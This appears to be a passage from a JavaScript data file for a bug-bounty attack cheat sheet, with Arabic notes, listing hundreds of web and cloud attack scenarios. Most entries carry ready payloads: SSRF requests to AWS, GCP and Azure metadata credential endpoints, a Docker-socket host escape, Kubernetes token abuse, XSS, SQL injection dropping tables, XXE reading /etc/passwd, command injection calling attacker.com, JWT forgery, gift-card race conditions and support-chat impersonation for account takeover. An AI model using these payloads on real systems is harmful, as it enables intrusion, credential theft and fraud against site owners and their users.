{id:'dom07',name:'DOM-based Cookie Manipulation',sev:'high',tags:['dom','cookie'],desc:'تغيير cookies من الـ DOM',detail:`<ul><li><code>document.cookie = 'session=' + location.hash.slice(1)</code></li><li>ابعت: <code>#malicious_session</code></li></ul>`},
{id:'dom08',name:'DOM-based JSONP Injection',sev:'high',tags:['dom','jsonp','xss'],desc:'JSONP callback injection',detail:`<ul><li><code>&lt;script src='/api/data?callback=userInput'&gt;&lt;/script&gt;</code></li><li><code>callback=alert(1)//</code></li></ul>`}
]}
,{id:'cloud3',title:'Cloud Attacks — Exploitation',icon:'⚡',color:'#1e40af',items:[
{id:'cld3_01',name:'AWS — IMDS v1 vs v2 Bypass',sev:'critical',tags:['aws','ssrf','imds'],desc:'SSRF على AWS IMDSv1 عبر IMDSv2 bypass',detail:`<ul><li>IMDSv2 يحتاج PUT request أولاً</li><li>IMDSv1 مش محتاج = أسهل للـ SSRF</li><li>جرب الاتنين</li></ul>`},
{id:'cld3_02',name:'AWS — Lambda Function Environment Variables',sev:'critical',tags:['aws','lambda','secrets'],desc:'استخراج environment variables من Lambda',detail:`<ul><li>عبر SSRF أو LFI: <code>/proc/self/environ</code></li><li>اللي فيه: AWS credentials, database passwords</li></ul>`},
{id:'cld3_03',name:'AWS — ECS Task Metadata',sev:'critical',tags:['aws','ecs','ssrf'],desc:'SSRF على ECS task metadata',detail:`<ul><li><code>http://169.254.170.2/v2/credentials/role-id</code></li><li>الـ role credentials متاحة للـ tasks</li></ul>`},
{id:'cld3_04',name:'GCP — Cloud Run Metadata',sev:'critical',tags:['gcp','cloud-run','ssrf'],desc:'SSRF على GCP Cloud Run metadata',detail:`<ul><li><code>http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token</code></li></ul>`},
{id:'cld3_05',name:'Azure — Function App Identity',sev:'critical',tags:['azure','functions','ssrf'],desc:'SSRF على Azure Function App identity',detail:`<ul><li><code>http://169.254.169.254/metadata/identity/oauth2/token</code></li><li>Header: <code>Metadata: true</code></li></ul>`},
{id:'cld3_06',name:'Kubernetes — Pod Service Account Abuse',sev:'critical',tags:['kubernetes','serviceaccount'],desc:'استخدام pod service account للـ privilege escalation',detail:`<ul><li>الـ token في: <code>/var/run/secrets/kubernetes.io/serviceaccount/token</code></li><li><code>kubectl --token=$(cat token) get secrets</code></li></ul>`},
{id:'cld3_07',name:'Docker — Socket Mounting Exploitation',sev:'critical',tags:['docker','socket','rce'],desc:'استغلال Docker socket mount',detail:`<ul><li><code>/var/run/docker.sock</code> مـ mount في container</li><li><code>docker -H unix:///var/run/docker.sock run -v /:/mnt alpine chroot /mnt sh</code></li></ul>`},
{id:'cld3_08',name:'CI/CD — Environment Variable Injection',sev:'critical',tags:['cicd','injection','secrets'],desc:'حقن environment variables في الـ CI/CD',detail:`<ul><li>في بعض الـ CI systems: set env vars في PR comments</li><li><code>/set-env AWS_SECRET_ACCESS_KEY=attacker_key</code></li></ul>`}
]}
,{id:'misc2',title:'Miscellaneous Vulnerabilities',icon:'🎲',color:'#5b21b6',items:[
{id:'ms2_01',name:'SSRF via PDF Watermark',sev:'high',tags:['ssrf','pdf'],desc:'SSRF في PDF watermark feature',detail:`<ul><li>لو الـ app بيضيف watermark من URL</li><li><code>watermark_url=http://169.254.169.254/</code></li></ul>`},
{id:'ms2_02',name:'Insecure Cryptography — ECB Mode',sev:'high',tags:['crypto','ecb'],desc:'استخدام ECB mode في التشفير',detail:`<ul><li>ECB mode = نفس الـ plaintext → نفس الـ ciphertext</li><li>ممكن تكتشف patterns وتتلاعب في الـ ciphertext</li></ul>`},
{id:'ms2_03',name:'Insecure Cryptography — Padding Oracle',sev:'critical',tags:['crypto','padding-oracle'],desc:'Padding oracle attack',detail:`<ul><li>الـ server بيرجع different errors للـ valid vs invalid padding</li><li>ممكن تفك تشفير أي ciphertext</li></ul>`},
{id:'ms2_04',name:'JWT — Weak RSA Key Size',sev:'high',tags:['jwt','rsa','crypto'],desc:'RSA key صغير في JWT = قابل للـ factoring',detail:`<ul><li>RSA 512-bit = قابل للـ factoring في ساعات</li><li>استخدم factordb.com أو yafu</li></ul>`},
{id:'ms2_05',name:'Race Condition — Two Players Same Item',sev:'high',tags:['race-condition','game','logic'],desc:'Race condition في multiplayer features',detail:`<ul><li>كلاهما يدعيان نفس الـ item في نفس الوقت</li></ul>`},
{id:'ms2_06',name:'Insecure Random Number Generation',sev:'high',tags:['crypto','random'],desc:'الـ random numbers متوقعة',detail:`<ul><li>Math.random() في JS = not cryptographically secure</li><li>بعض الـ tokens بتستخدم timestamp فقط</li></ul>`},
{id:'ms2_07',name:'Second-Order Injection',sev:'critical',tags:['injection','sqli','stored'],desc:'حقن بيتخزن ثم يتنفذ لاحقاً',detail:`<ul><li>حقن: <code>admin'--</code> في username</li><li>لما يتاستخدم الـ username في SQL query لاحقاً = SQLi</li></ul>`},
{id:'ms2_08',name:'Type Juggling — PHP Loose Comparison',sev:'critical',tags:['php','type-juggling','logic'],desc:'PHP loose comparison = bypass',detail:`<ul><li><code>0 == 'anything'</code> = true في PHP</li><li>إرسال <code>token=0</code> بدل الـ string token</li></ul>`},
{id:'ms2_09',name:'Mass Assignment via HTTP PATCH',sev:'high',tags:['mass-assignment','api'],desc:'Mass assignment عبر PATCH method',detail:`<ul><li>PATCH بيعمل partial update</li><li>حقن extra fields: <code>{"role":"admin"}</code></li></ul>`},
{id:'ms2_10',name:'Insecure File Upload — Polyglot Files',sev:'high',tags:['file-upload','polyglot'],desc:'رفع polyglot files تبدو زي images',detail:`<ul><li>ملف بيبدو زي image بس بيحتوي على PHP code</li><li>GIFAR: GIF + JAR في نفس الملف</li></ul>`},
{id:'ms2_11',name:'HTTP Parameter Fragmentation',sev:'high',tags:['hpp','bypass'],desc:'تقسيم parameters لتجاوز الـ WAF',detail:`<ul><li><code>?param=val1&param=val2</code></li><li>الـ WAF بيشوف val1 الـ server بيجمعهم</li></ul>`},
{id:'ms2_12',name:'Relative Path Overwrite',sev:'high',tags:['css','rpo'],desc:'استغلال RPO لـ CSS injection',detail:`<ul><li><code>https://target.com/a/b/page</code></li><li>CSS import: <code>./style.css</code> → <code>https://target.com/a/b/style.css</code></li></ul>`},
{id:'ms2_13',name:'HTTP Response Header Injection',sev:'high',tags:['headers','injection','crlf'],desc:'حقن CRLF في response headers',detail:`<ul><li>في أي reflected parameter: جرب <code>%0d%0a</code></li><li><code>value%0d%0aSet-Cookie:evil=true</code></li></ul>`},
{id:'ms2_15',name:'Cross-Site Script Inclusion (XSSI)',sev:'high',tags:['xssi','xss','cors'],desc:'استغلال XSSI لسرقة sensitive JSON/JS data',detail:`<ul><li><code>&lt;script src='https://target.com/api/user'&gt;&lt;/script&gt;</code></li><li>لو الـ response JSON/JS = ممكن تقرأه</li></ul>`}
]}
,{id:'reconexploit',title:'Recon to Exploit Techniques',icon:'🗺️',color:'#134e4a',items:[
{id:'re3_01',name:'JS Beautify + Analysis for Hidden Endpoints',sev:'high',tags:['recon','js','endpoints'],desc:'تحليل minified JS للـ hidden logic',detail:`<ul><li>استخدم: js-beautify, prettier</li><li>دور على: commented code, TODO, internal URLs</li></ul>`},
{id:'re3_02',name:'Mobile Traffic Interception for API Discovery',sev:'high',tags:['recon','mobile','api'],desc:'Intercept mobile traffic لاكتشاف APIs',detail:`<ul><li>Burp + Android emulator</li><li>شوف APIs مش موجودة في الـ web</li></ul>`},
{id:'re3_03',name:'Exposed Kubernetes Secrets',sev:'critical',tags:['recon','kubernetes','secrets'],desc:'اكتشاف Kubernetes secrets',detail:`<ul><li><code>kubectl get secrets -n production</code></li><li>Docker images ممكن تحتوي على hardcoded secrets</li></ul>`},
{id:'re3_04',name:'Content Discovery via Archive Analysis',sev:'high',tags:['recon','archive'],desc:'اكتشاف endpoints من web archives',detail:`<ul><li><code>gau target.com | sort | uniq</code></li><li><code>waybackurls target.com | grep '?'</code></li></ul>`},
{id:'re3_05',name:'Google Dork — Exposed Config Files',sev:'critical',tags:['recon','google-dork','secrets'],desc:'Config files مكشوفة على Google',detail:`<ul><li><code>site:target.com filetype:env</code></li><li><code>site:target.com filetype:config</code></li></ul>`},
{id:'re3_06',name:'Shodan Recon — Target Infrastructure',sev:'high',tags:['recon','shodan'],desc:'اكتشاف infrastructure بـ Shodan',detail:`<ul><li><code>org:"target company" port:6379</code></li><li><code>ssl:"target.com" port:8080</code></li></ul>`},
{id:'re3_07',name:'APK Static Analysis — Firebase URLs',sev:'critical',tags:['recon','mobile','firebase'],desc:'اكتشاف Firebase URLs من APK',detail:`<ul><li>apktool d app.apk</li><li>grep -r 'firebaseio.com' ./</li><li>جرب الوصول للـ Firebase database</li></ul>`},
{id:'re3_08',name:'Secret Scanning in Docker Images',sev:'critical',tags:['recon','docker','secrets'],desc:'اكتشاف secrets في Docker images',detail:`<ul><li>docker pull target/app:latest</li><li>docker history image</li><li>strings + grep للـ secrets</li></ul>`}]}
,{id:'extra1',title:'Additional High-Impact Scenarios',icon:'⚡',color:'#0c4a6e',items:[
{id:'ex01',name:'SSRF via DNS Lookup Feature',sev:'critical',tags:['ssrf','dns'],desc:'DNS lookup feature = SSRF',detail:`<ul><li><code>POST /tools/dns-lookup {"domain":"169.254.169.254"}</code></li><li>جرب: internal IPs, metadata URLs</li></ul>`},
{id:'ex02',name:'SSRF via URL Preview Feature',sev:'critical',tags:['ssrf','preview'],desc:'URL preview/thumbnail feature = SSRF',detail:`<ul><li>Link preview, thumbnail generator</li><li>جرب internal URLs</li></ul>`},
{id:'ex03',name:'IDOR in Admin User Management',sev:'critical',tags:['idor','admin'],desc:'IDOR على admin user management',detail:`<ul><li><code>DELETE /admin/users/victim_id</code></li><li><code>PUT /admin/users/victim_id {"role":"banned"}</code></li></ul>`},
{id:'ex04',name:'Reflected XSS in Search Parameter',sev:'high',tags:['xss','reflected'],desc:'Reflected XSS في search functionality',detail:`<ul><li><code>/search?q=&lt;script&gt;alert(1)&lt;/script&gt;</code></li><li>شوف لو الـ query بيتعكس في الـ response</li></ul>`},
{id:'ex05',name:'Stored XSS via Comment/Review System',sev:'high',tags:['xss','stored'],desc:'Stored XSS في comments أو reviews',detail:`<ul><li>حقن payload في comment</li><li>لما الـ admin يراجع = blind XSS</li></ul>`},
{id:'ex06',name:'JWT None Algorithm + Role Escalation',sev:'critical',tags:['jwt','algorithm','privesc'],desc:'JWT alg:none + role:admin',detail:`<ul><li><code>{"alg":"none"}</code> + <code>{"role":"admin"}</code></li><li>احذف الـ signature</li></ul>`},
{id:'ex07',name:'Race Condition on Gift Card Redemption',sev:'critical',tags:['race-condition','financial'],desc:'Race condition على gift card',detail:`<ul><li>استخدم نفس الـ gift card code في parallel requests</li></ul>`},
{id:'ex08',name:'XXE in SAML Authentication',sev:'critical',tags:['xxe','saml','ato'],desc:'XXE في SAML assertion',detail:`<ul><li>حقن XXE في SAML response</li><li>اقرأ /etc/passwd أو AWS metadata</li></ul>`},
{id:'ex09',name:'Prototype Pollution in Query Parser',sev:'critical',tags:['prototype-pollution','nodejs'],desc:'Prototype pollution في URL query parser',detail:`<ul><li><code>?__proto__[admin]=1</code></li><li><code>?constructor[prototype][admin]=1</code></li></ul>`},
{id:'ex10',name:'Mass Assignment in Registration Form',sev:'critical',tags:['mass-assignment','registration'],desc:'Mass assignment في register endpoint',detail:`<ul><li><code>POST /register {"name":"x","email":"x@x.com","role":"admin"}</code></li></ul>`},
{id:'ex11',name:'CORS via Null Origin in iframe',sev:'high',tags:['cors','null-origin'],desc:'استغلال null origin من sandbox iframe',detail:`<ul><li><code>&lt;iframe sandbox='allow-scripts' src='data:text/html,&lt;script&gt;fetch("https://target.com/api",{credentials:"include"})&lt;/script&gt;'&gt;&lt;/iframe&gt;</code></li></ul>`},
{id:'ex12',name:'Path Traversal via Archive Upload',sev:'critical',tags:['path-traversal','zip-slip'],desc:'Path traversal في archive extraction',detail:`<ul><li>ارفع ZIP بـ malicious filenames</li><li><code>../../webroot/evil.php</code></li></ul>`},
{id:'ex13',name:'HTTP Smuggling via Browser',sev:'critical',tags:['smuggling','browser'],desc:'Browser-powered request smuggling',detail:`<ul><li>بعض الـ smuggling attacks ممكن تتنفذ من browser مباشرة</li></ul>`},
{id:'ex14',name:'Command Injection via User-Agent',sev:'critical',tags:['cmdi','headers'],desc:'Command injection في User-Agent header',detail:`<ul><li><code>User-Agent: ; cat /etc/passwd #</code></li><li>بعض الـ apps بتـ log وتـ process الـ User-Agent</li></ul>`},
{id:'ex15',name:'SQLi via Cookie Parameter',sev:'critical',tags:['sqli','cookie'],desc:'SQL injection في cookie value',detail:`<ul><li><code>Cookie: session='; DROP TABLE users--</code></li><li>بعض الـ apps بتـ query DB بالـ session cookie</li></ul>`},
{id:'ex16',name:'SSRF via Email Import Feature',sev:'critical',tags:['ssrf','email','import'],desc:'Import emails = SSRF',detail:`<ul><li><code>POST /import-email {"imap_server":"169.254.169.254"}</code></li></ul>`},
{id:'ex17',name:'XSS via File Upload Filename',sev:'high',tags:['xss','file-upload'],desc:'XSS في filename المعروض',detail:`<ul><li>ارفع ملف باسم: <code>&lt;img src=x onerror=alert(1)&gt;.jpg</code></li><li>لو الـ filename بيتعرض بدون encoding = XSS</li></ul>`},
{id:'ex18',name:'NoSQL Injection in Headers',sev:'critical',tags:['nosql','headers'],desc:'NoSQL injection في HTTP headers',detail:`<ul><li><code>X-User-ID[$ne]=invalid</code></li><li><code>Authorization: Bearer {"$gt":""}</code></li></ul>`},
{id:'ex20',name:'Insecure JWT Storage in localStorage',sev:'medium',tags:['jwt','localstorage','xss'],desc:'JWT مخزن في localStorage = XSS exposure',detail:`<ul><li><code>localStorage.getItem('token')</code></li><li>أي XSS = سرقة الـ JWT</li></ul>`},
{id:'ex21',name:'GraphQL — Nested Query Injection',sev:'critical',tags:['graphql','injection'],desc:'SQL/NoSQL injection عبر GraphQL',detail:`<ul><li>GraphQL بيمرر الـ variables للـ DB</li><li><code>{user(id: "1 OR 1=1")}</code></li></ul>`},
{id:'ex22',name:'Cache Poisoning via Fat GET',sev:'high',tags:['cache','poison','fat-get'],desc:'Cache poisoning بـ GET body',detail:`<ul><li>ابعت GET request مع body</li><li>الـ cache key مش بيأخد الـ body في الاعتبار</li></ul>`},
{id:'ex23',name:'Blind SSRF via Metadata in Images',sev:'high',tags:['ssrf','blind','image'],desc:'Blind SSRF عبر image metadata processing',detail:`<ul><li>ارفع image بـ metadata تحتوي على external URL</li><li>الـ server بيتبع الـ URL لـ metadata processing</li></ul>`},
{id:'ex24',name:'Race Condition on Account Verification',sev:'high',tags:['race-condition','verification'],desc:'Race condition على account verification',detail:`<ul><li>ابعت verification + re-request verification في parallel</li><li>الـ account ممكن يكون verified بدون إكمال الـ flow</li></ul>`},
{id:'ex25',name:'Broken Authentication via API Gateway Bypass',sev:'critical',tags:['auth','api-gateway','bypass'],desc:'تجاوز الـ API Gateway authentication',detail:`<ul><li>الـ API Gateway بيتحقق من auth</li><li>Internal services ممكن ما بتتحققش</li><li>SSRF للوصول للـ internal service مباشرة</li></ul>`},
{id:'ex26',name:'JWT — Clock Skew Abuse for Token Extension',sev:'high',tags:['jwt','expiry','timing'],desc:'استغلال clock skew لتمديد JWT validity',detail:`<ul><li>الـ servers بيسمحوا بـ skew بضع دقائق</li><li>جرب tokens منتهية بـ few minutes</li></ul>`},
{id:'ex27',name:'Subdomain Enumeration → Admin Panel Discovery',sev:'critical',tags:['recon','subdomain','admin'],desc:'اكتشاف admin panel عبر subdomain enumeration',detail:`<ul><li>admin.target.com, manage.target.com</li><li>staging.target.com مع default credentials</li></ul>`},
{id:'ex28',name:'SSRF via Calendar/Feed Import',sev:'high',tags:['ssrf','calendar'],desc:'SSRF في calendar/feed import feature',detail:`<ul><li><code>POST /calendar/import {"url":"http://169.254.169.254/"}</code></li></ul>`},
{id:'ex29',name:'IDOR in Support Ticket System',sev:'high',tags:['idor','support'],desc:'IDOR في support tickets',detail:`<ul><li><code>GET /tickets/12345</code> → غير 12345</li><li>الـ tickets ممكن تحتوي على sensitive info</li></ul>`},
{id:'ex30',name:'Race Condition — Multiple Signup Bonuses',sev:'high',tags:['race-condition','financial'],desc:'Multiple signup bonuses بـ race condition',detail:`<ul><li>ابعت signup requests في parallel</li><li>كل request ناجح بيديك bonus</li></ul>`},
{id:'ex31',name:'Blind XSS via Error Reporting',sev:'critical',tags:['xss','blind','error'],desc:'Blind XSS في error reporting systems',detail:`<ul><li>حقن XSS payload في error messages</li><li>لما developer يشوف الـ error = XSS</li></ul>`},
{id:'ex32',name:'CORS — Whitelist Bypass via Protocol',sev:'high',tags:['cors','bypass','protocol'],desc:'تجاوز CORS whitelist بتغيير الـ protocol',detail:`<ul><li><code>Origin: http://target.com</code> بدل <code>https://</code></li><li>بعض الـ servers بيقبلوا HTTP origin على HTTPS</li></ul>`},
{id:'ex33',name:'SSRF via Webhook Replay',sev:'critical',tags:['ssrf','webhook','replay'],desc:'إعادة إرسال webhook لـ internal endpoint',detail:`<ul><li>احتفظ بـ webhook event</li><li>غير الـ callback URL لـ internal IP</li><li>أعد إرسال الـ event</li></ul>`},
{id:'ex34',name:'Type Confusion in GraphQL Variables',sev:'high',tags:['graphql','type-confusion'],desc:'Type confusion في GraphQL variables',detail:`<ul><li><code>{user(id: [1,2,3])}</code> بدل <code>{user(id: 1)}</code></li><li>الـ resolver ممكن يتصرف بشكل غير متوقع</li></ul>`},
{id:'ex35',name:'SSTI in Email Template Engine',sev:'critical',tags:['ssti','email','rce'],desc:'SSTI في email template engine',detail:`<ul><li>بعض الـ apps بتستخدم template engine للـ emails</li><li>حقن في: name, subject, body fields</li></ul>`},
{id:'ex36',name:'SQL Injection via JSON Body',sev:'critical',tags:['sqli','json'],desc:'SQL injection في JSON request body',detail:`<ul><li><code>{"name":"x' OR '1'='1"}</code></li><li>بعض الـ ORMs بتبني queries من JSON directly</li></ul>`},
{id:'ex37',name:'SSRF via Profile Background URL',sev:'high',tags:['ssrf','profile'],desc:'SSRF في profile background image URL',detail:`<ul><li><code>POST /profile {"background_url":"http://169.254.169.254/"}</code></li></ul>`},
{id:'ex38',name:'Cache Poisoning via User-Controlled Header',sev:'critical',tags:['cache','poison','headers'],desc:'Cache poisoning بـ user-controlled header',detail:`<ul><li>الـ server بيعكس header في الـ response وبيـ cache الـ response</li><li>Poison الـ cache بـ XSS payload</li></ul>`},
{id:'ex39',name:'IDOR in Email Notification Settings',sev:'high',tags:['idor','email','notifications'],desc:'IDOR على email notification preferences',detail:`<ul><li><code>PUT /users/123/notifications</code> → غير 123</li><li>تغيير email أو unsubscribe لـ user تاني</li></ul>`},
{id:'ex40',name:'Insecure Object Deserialization via File Import',sev:'critical',tags:['deserialization','file-import','rce'],desc:'Deserialization في file import feature',detail:`<ul><li>ارفع serialized Java/PHP/Python object</li><li><code>.ser</code>, <code>.pkl</code>, <code>.rdb</code> files</li></ul>`},
{id:'ex41',name:'Rate Limit Bypass via Account Rotation',sev:'high',tags:['rate-limit','bypass'],desc:'تجاوز rate limit بـ rotation بين accounts',detail:`<ul><li>الـ rate limit على الـ account مش الـ IP</li><li>عندك 100 account = 100x rate limit</li></ul>`},
{id:'ex42',name:'CSRF Token Fixation',sev:'high',tags:['csrf','token-fixation'],desc:'تثبيت الـ CSRF token لـ victim',detail:`<ul><li>XSS أو header injection لتثبيت CSRF token معروف</li><li>استخدم الـ token المعروف في CSRF attack</li></ul>`},
{id:'ex43',name:'Path Traversal via Content-Disposition Header',sev:'high',tags:['path-traversal','headers'],desc:'Path traversal في Content-Disposition filename',detail:`<ul><li><code>Content-Disposition: attachment; filename="../../evil.php"</code></li></ul>`},
{id:'ex45',name:'OAuth Token Leakage via Analytics',sev:'critical',tags:['oauth','token-leakage','analytics'],desc:'OAuth token في URL بيتسرب لـ analytics',detail:`<ul><li>Token في URL fragment: <code>#access_token=xyz</code></li><li>بيتبعت في Referer لـ Google Analytics</li></ul>`},
{id:'ex46',name:'GraphQL — CSRF via Simple POST',sev:'high',tags:['graphql','csrf'],desc:'GraphQL بيقبل simple POST = CSRF possible',detail:`<ul><li><code>Content-Type: application/x-www-form-urlencoded</code></li><li><code>query=mutation{deleteAccount}</code></li></ul>`},
{id:'ex47',name:'XXE via File Conversion Service',sev:'critical',tags:['xxe','file-conversion'],desc:'XXE في file conversion (Word to PDF, etc.)',detail:`<ul><li>DOCX → PDF conversion</li><li>حقن XXE في الـ DOCX XML files</li></ul>`},
{id:'ex48',name:'Blind Command Injection via Email Field',sev:'critical',tags:['cmdi','email','blind'],desc:'Blind command injection في email field',detail:`<ul><li><code>victim@example.com; nslookup attacker.com</code></li><li>استخدم interactsh للـ DNS callback</li></ul>`},
{id:'ex49',name:'SSRF via OAuth Provider URL',sev:'high',tags:['ssrf','oauth'],desc:'SSRF في OAuth provider callback',detail:`<ul><li>غير الـ token endpoint URL في OAuth config</li><li>جرب internal URLs</li></ul>`},
{id:'ex50',name:'Mass User Data Exposure via GraphQL',sev:'critical',tags:['graphql','data-exfil'],desc:'استخراج كل users data عبر GraphQL',detail:`<ul><li>Introspection → اكتشف users query</li><li><code>{users{id,email,password,creditCard}}</code></li></ul>`}
]}
,{id:'extra2',title:'Final Scenarios — Completing 1000',icon:'🏆',color:'#1a1a2e',items:[
{id:'fin01',name:'HTTP Verb Tunneling via X-HTTP-Method',sev:'high',tags:['method','bypass'],desc:'تجاوز HTTP method restrictions',detail:`<ul><li><code>POST /resource X-HTTP-Method: DELETE</code></li><li>الـ firewall بيبلوك DELETE بس مش POST مع override</li></ul>`},
{id:'fin02',name:'SSRF via Slack/Teams Webhook',sev:'high',tags:['ssrf','webhook'],desc:'SSRF عبر Slack/Teams webhook integration',detail:`<ul><li><code>webhook_url=http://169.254.169.254/</code></li><li>الـ app بيبعت request للـ URL</li></ul>`},
{id:'fin03',name:'Account Takeover via Support Chat',sev:'high',tags:['ato','social','support'],desc:'ATO عبر social engineering في support chat',detail:`<ul><li>ادعي إنك الـ victim في الـ support chat</li><li>بعض الـ support teams بتعمل password reset بدون verification</li></ul>`},
{id:'fin04',name:'IDOR via HTTP Range Header File Access',sev:'high',tags:['idor','range-header'],desc:'تحميل جزء من ملف user تاني بـ Range header',detail:`<ul><li><code>Range: bytes=0-500</code></li><li>مع IDOR على file ID</li></ul>`},
{id:'fin05',name:'Stored XSS via Profile Picture Caption',sev:'high',tags:['xss','stored','profile'],desc:'Stored XSS في caption أو description',detail:`<ul><li>حقن في image caption, alt text, description</li><li>لما users تانيين يشوفوا الـ profile = XSS</li></ul>`},
{id:'fin06',name:'CSRF via Multipart Boundary Injection',sev:'high',tags:['csrf','multipart'],desc:'CSRF عبر multipart/form-data',detail:`<ul><li>البراوزر بيسمح بـ cross-origin multipart</li><li>استخدم لـ CSRF على endpoints بتقبل multipart</li></ul>`},
{id:'fin07',name:'Race Condition on Voucher Generation',sev:'critical',tags:['race-condition','financial'],desc:'توليد vouchers متعددة بـ race',detail:`<ul><li>ابعت voucher generation requests في parallel</li><li>بعض الـ systems بتولد voucher لكل request ناجح</li></ul>`},
{id:'fin08',name:'IDOR in Admin Reports',sev:'critical',tags:['idor','admin','reports'],desc:'الوصول لـ admin reports بـ IDOR',detail:`<ul><li><code>GET /api/reports/monthly-revenue</code></li><li>جرب بدون admin token</li></ul>`},
{id:'fin09',name:'XSS via HTTP Response Header Reflection',sev:'high',tags:['xss','headers'],desc:'XSS في reflected response headers',detail:`<ul><li><code>X-Custom-Header</code> بيتعكس في الـ response body</li><li>حقن XSS payload في الـ header</li></ul>`},
{id:'fin10',name:'NoSQL Injection via Array Parameters',sev:'critical',tags:['nosql','injection'],desc:'NoSQL injection عبر array parameters',detail:`<ul><li><code>?ids[]=1&ids[][$ne]=invalid</code></li><li><code>?filter[$where]=sleep(1000)</code></li></ul>`},
{id:'fin11',name:'SSRF via Image Resize Service',sev:'critical',tags:['ssrf','image'],desc:'SSRF في image resize/convert service',detail:`<ul><li><code>POST /images/resize {"url":"http://169.254.169.254/"}</code></li></ul>`},
{id:'fin12',name:'JWT — Claim Confusion via typ Header',sev:'high',tags:['jwt','confusion'],desc:'Confusion بين JWT types',detail:`<ul><li><code>typ: AT+JWT</code> vs <code>typ: ID_TOKEN</code></li><li>بعض الـ servers بيقبلوا أي type</li></ul>`},
{id:'fin13',name:'GraphQL — Subscription to Private Events',sev:'critical',tags:['graphql','subscription','idor'],desc:'الاشتراك في events خاصة بـ users تانيين',detail:`<ul><li><code>subscription { userActivity(userId: victim_id) }</code></li></ul>`},
{id:'fin14',name:'Cache Poisoning via Accept-Language Header',sev:'high',tags:['cache','poison','headers'],desc:'Cache poisoning بـ Accept-Language',detail:`<ul><li>لو الـ server بيعكس Accept-Language في response + cache hit</li><li>Poison بـ XSS payload</li></ul>`},
{id:'fin15',name:'Path Traversal in Template Loading',sev:'critical',tags:['path-traversal','ssti'],desc:'Path traversal في template loading = SSTI',detail:`<ul><li><code>?template=../../etc/passwd</code></li><li><code>?template=../../proc/self/environ</code></li></ul>`},
{id:'fin16',name:'SSRF via Currency Conversion API',sev:'high',tags:['ssrf','api'],desc:'SSRF في currency conversion feature',detail:`<ul><li><code>POST /convert {"api_url":"http://169.254.169.254/"}</code></li></ul>`},
{id:'fin17',name:'Race Condition on Rate Limit Reset',sev:'high',tags:['race-condition','rate-limit'],desc:'Race condition على rate limit reset',detail:`<ul><li>عند reset الـ counter: ابعت requests في الـ reset window</li></ul>`},
{id:'fin18',name:'Blind SSRF via PDF Annotation',sev:'high',tags:['ssrf','pdf','blind'],desc:'Blind SSRF في PDF annotation feature',detail:`<ul><li>في PDF annotations: حط external URLs</li><li>الـ server بيفتحهم للـ preview</li></ul>`},
{id:'fin19',name:'XXE via RSS Feed Parser',sev:'critical',tags:['xxe','rss'],desc:'XXE في RSS feed parser',detail:`<ul><li><code>&lt;?xml version="1.0"?&gt;&lt;!DOCTYPE foo [&lt;!ENTITY xxe SYSTEM "file:///etc/passwd"&gt;]&gt;&lt;rss&gt;&lt;channel&gt;&lt;title&gt;&amp;xxe;&lt;/title&gt;&lt;/channel&gt;&lt;/rss&gt;</code></li></ul>`},
{id:'fin20',name:'IDOR in Two-Factor Auth Backup Codes',sev:'critical',tags:['idor','2fa','backup-codes'],desc:'الوصول لـ backup codes لـ user تاني',detail:`<ul><li><code>GET /users/victim_id/backup-codes</code></li></ul>`},
{id:'fin21',name:'Broken Object Property Level Authorization',sev:'high',tags:['bopla','api','idor'],desc:'BOPLA: الوصول لـ properties ممنوعة',detail:`<ul><li><code>GET /users/me</code> بيرجع: id, name</li><li><code>GET /users/me?fields=id,name,password_hash</code></li></ul>`},
{id:'fin22',name:'SSRF via Git Clone Feature',sev:'critical',tags:['ssrf','git'],desc:'SSRF في git clone functionality',detail:`<ul><li><code>POST /projects/import {"git_url":"http://169.254.169.254/"}</code></li></ul>`},
{id:'fin23',name:'Clickjacking on API Token Generation',sev:'high',tags:['clickjacking','api-key'],desc:'Clickjacking على API token generation',detail:`<ul><li>iframe على /settings/api-tokens</li><li>victim بيولد token والأتاكر يقرأه</li></ul>`},
{id:'fin24',name:'Race Condition on Points Transfer',sev:'critical',tags:['race-condition','financial','points'],desc:'Race condition على transfer points',detail:`<ul><li>ابعت transfer + spend في نفس الوقت</li><li>الـ balance ممكن يبقى negative</li></ul>`},
{id:'fin25',name:'CSRF — JSON Hijacking via Array Response',sev:'high',tags:['csrf','json-hijacking'],desc:'JSON hijacking بـ array response',detail:`<ul><li>لو الـ API بترجع JSON array كـ root</li><li><code>&lt;script src='/api/users'&gt;&lt;/script&gt;</code></li><li>override Array constructor لقراءة البيانات</li></ul>`},
{id:'fin26',name:'Stored XSS via Webhook Event Data',sev:'critical',tags:['xss','stored','webhook'],desc:'Stored XSS في webhook event viewer',detail:`<ul><li>ابعت webhook event بـ XSS payload في الـ body</li><li>لما الـ admin يشوف الـ event = XSS</li></ul>`},
{id:'fin27',name:'SSRF via SSO Metadata URL',sev:'critical',tags:['ssrf','sso','metadata'],desc:'SSRF في SSO metadata URL configuration',detail:`<ul><li><code>POST /sso/configure {"metadata_url":"http://169.254.169.254/"}</code></li></ul>`},
{id:'fin28',name:'Insecure Direct Object Reference in Logs',sev:'high',tags:['idor','logs'],desc:'الوصول لـ logs بتاعة users تانيين',detail:`<ul><li><code>GET /api/logs?user_id=victim_id</code></li></ul>`},
{id:'fin29',name:'HTTP Request Smuggling via Proxy Misconfiguration',sev:'critical',tags:['smuggling','proxy'],desc:'Request smuggling بسبب proxy misconfiguration',detail:`<ul><li>بعض الـ proxies مش بتـ forward الـ TE header صح</li><li>يسمح بـ CL.TE smuggling</li></ul>`},
{id:'fin30',name:'Mass Assignment in Password Change',sev:'critical',tags:['mass-assignment','password','ato'],desc:'Mass assignment في password change endpoint',detail:`<ul><li><code>POST /change-password {"new_password":"x","user_id":"victim_id"}</code></li></ul>`},
{id:'fin31',name:'SSRF via Font Loading in PDF',sev:'high',tags:['ssrf','pdf','font'],desc:'SSRF في font loading في PDF generation',detail:`<ul><li><code>@font-face { src: url('http://169.254.169.254/'); }</code></li></ul>`},
{id:'fin32',name:'XSS via SVG foreignObject',sev:'high',tags:['xss','svg'],desc:'XSS عبر SVG foreignObject element',detail:`<ul><li><code>&lt;svg&gt;&lt;foreignObject&gt;&lt;script&gt;alert(1)&lt;/script&gt;&lt;/foreignObject&gt;&lt;/svg&gt;</code></li></ul>`},
{id:'fin33',name:'Race Condition on Token Refresh → Double Sessions',sev:'high',tags:['race-condition','jwt','session'],desc:'Double sessions بـ race condition على token refresh',detail:`<ul><li>ابعت 2 refresh requests في parallel</li><li>الاتنين بيحصلوا على valid tokens</li></ul>`},
